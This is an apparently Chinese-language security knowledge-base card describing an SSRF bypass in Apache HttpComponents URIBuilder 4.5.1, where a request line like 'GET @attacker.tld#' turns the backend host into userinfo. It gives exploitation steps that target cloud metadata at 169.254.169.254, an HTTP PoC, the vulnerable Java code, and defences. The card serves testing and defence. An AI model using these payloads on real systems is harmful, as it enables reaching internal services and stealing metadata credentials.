---
id: web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass
title: Apache HttpComponents URIBuilder 4.5.1 不校验 raw URI 以 / 开头：请求行 @host 与 backend host 拼成 userinfo@host，反向代理改连攻击者主机
type: scenario
domain: web
path: web/generic/ssrf
technique: apache-uribuilder-raw-uri-userinfo-ssrf
aliases:
- URIBuilder SSRF
- HttpComponents 4.5.1 SSRF
- public-backend@host
- 请求行 @ 绕过
- userinfo 混淆 SSRF
- Cracking the lens URIBuilder
tags:
- ssrf
- java
- apache-httpcomponents
- uribuilder
- userinfo
- request-line
- reverse-proxy
- filter-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-16'
affected_versions: Apache HttpComponents 4.5.1（原文明确该版本不校验 / 前缀；其他版本未验证）
verification:
  verified_by: verifier-V837
  verified_at: '2026-11-16T00:10:35+08:00'
  notes: 已对照原文核对：原文代码 getRawUri()+URIBuilder(uri).setHost/Port/Scheme(backendURL).build()，明确 4.5.1 不检测 uri 是否以 / 开头，请求行 @host 拼接后成 http://public-backend@host（backend 成 userinfo，实际连接 host）；已按原文设置 affected_versions=Apache HttpComponents 4.5.1。未验证点：未实际复现，4.5.1 以外版本行为未验证，故 confidence medium。
---

## 一句话结论

反向代理若用 `new URIBuilder(ctx.getRequest().getRawUri()).setHost(backendURL.getHost()).setPort(...).setScheme(...).build()` 把用户可控的原始请求 URI 重写成后端地址，而 Apache HttpComponents 4.5.1 不要求 URI 以 `/` 开头，攻击者发送请求行 `GET @attacker.tld# HTTP/1.1` 就能让 build 出的 URL 变成 `http://public-backend@attacker.tld`：`public-backend`（原后端主机名）成了 userinfo，真正的请求主机变成 attacker.tld，代理被诱导向任意外部/内网地址发起请求，形成盲 SSRF。

## 原理

- **脆弱代码模式**：代理代码先取 `ctx.getRequest().getRawUri()`（原始请求行里的 request-target），再用 `new URIBuilder(uri).setHost(backendURL.getHost()).setPort(backendURL.getPort()).setScheme(backendURL.getScheme()).build()` 把 scheme/host/port 强制改回固定后端，期望得到「后端 + 用户路径」。
- **4.5.1 的前缀缺陷**：该版本 URIBuilder 不校验传入的 URI 是否是以 `/` 开头的相对路径。攻击者把 request-target 写成 `@attacker.tld#`（不以 `/` 开头），解析后它成为 URI 的 path/相对引用。
- **拼接产生 userinfo**：`build()` 输出时把 path 直接接在 authority 后面（没有补 `/` 分隔），得到 `http://public-backend@attacker.tld`。按 RFC 3986，authority 中最后一个 `@` 之前是 userinfo，于是 `public-backend` 被解析成用户名，host 变成 `attacker.tld`。
- **为什么危害成立**：后续 HttpClient 实际连接的是 `attacker.tld`，请求由代理服务器发起——从外部看是标准的无回显 SSRF；把 attacker.tld 换成内网 IP/内部主机名即可访问内网服务。注意 `@` 与 `#` 的配合用于截断后端拼接残留，payload 形式随实现略有变化。
- **与普通 URL 参数 SSRF 的区别**：攻击者不控制业务 URL 参数，而是控制请求行（request-target），利用的是「代理重写 URI」这一基础设施代码路径；因此常规参数白名单不覆盖。
- **版本相关**：原文测试环境为 Apache HttpComponents 4.5.1，明确说明该版本不检测 `/` 开头；其他版本行为需实际验证（本卡 confidence 标 medium）。

## 触发条件

- 反向代理/网关使用 HttpComponents URIBuilder 以「原始请求 URI + 固定后端 host/port/scheme」的方式构造转发 URL。
- 使用受影响版本（原文 4.5.1），不校验 request-target 必须以 `/` 开头。
- 攻击者能把 request-target 构造成 `@attacker.tld#` 这类不以 `/` 开头的形式（HTTP 服务器允许绝对形式/异常形式请求行）。
- 目标服务器出站可达攻击者地址或内网目标。

## 利用步骤

1. 识别代理行为：正常请求 `GET /path` 与异常请求 `GET @your-collaborator.tld#` 分别发送，观察 Collaborator 是否收到来自代理出口 IP 的 DNS/HTTP 交互。
2. 构造请求行：`GET @{{Host}}.{{Port}}.BSSRF-006.{{MY-DOMAIN}}# HTTP/1.1`，Host 头保持正常目标域名，带 `Cache-Control: no-transform`。
3. 收到回连后，把 `@` 后的主机换成内网地址/元数据地址（如 `@169.254.169.254#`）验证内网可达与危害。
4. 结合 Cracking the Lens 其它注入点（Header/参数）扩大命中面。

## PoC

```http
GET @{{Host}}.{{Port}}.BSSRF-006.{{MY-DOMAIN}}# HTTP/1.1
Host: target.example
Cache-Control: no-transform
User-Agent: Mozilla/5.0
Accept: */*
```

```java
// 脆弱写法（原文）
Url backendURL = "http://public-backend/";
String uri = ctx.getRequest().getRawUri();
URI proxyUri = new URIBuilder(uri)
        .setHost(backendURL.getHost())
        .setPort(backendURL.getPort())
        .setScheme(backendURL.getScheme())
        .build();
// 输入 "@attacker.tld#" 时 proxyUri == http://public-backend@attacker.tld
```

## 变体与关联

- **变体**：若代理额外做了 URL 解码，可对 `@` 做一次编码；`#` 可用 `?`、`%23` 或强制截断的其它字符替代，取决于下游解析器。
- **变体**：同一拼接缺陷也可用于绕过「只允许访问固定后端」的 SSRF 修复方案（把后端 host 变成 userinfo）。
- **关联**：[[web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe]]（该 payload 所属的盲 SSRF 探测方法）、[[web-generic-ssrf-host-header-routing-ssrf]]（Host 路由型 SSRF）、[[web-generic-ssrf-node-url-template-port-userinfo-crlf-bypass]]、[[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]]（其它解析器的 `@` 差异）。
- **边界**：HTTP 前端可能拒绝非 `/` 开头的 request-target（直接 400），此时需经支持 absolute-form 的代理/HTTP/2 `:path` 等路径投递；目标升级 HttpComponents 或业务代码校验 `/` 前缀后该链失效。

## 检测与防御

- **防御**：构造转发 URI 前校验 raw URI 必须以 `/` 开头且不含 `@`/绝对 URL；用白名单路径与固定 prefix 拼接，不用 URIBuilder 解析原始请求行。
- **加固**：升级 Apache HttpComponents 到修复版本；反向代理只接受 origin-form request-target；出站访问白名单 + 禁止代理出网。
- **检测**：请求行不以 `/` 开头或含 `@`、`#`；代理日志出现 `http://backend@外部域名` 形式的构造结果；代理突发向 Collaborator/未知域名发起 DNS/HTTP 请求。
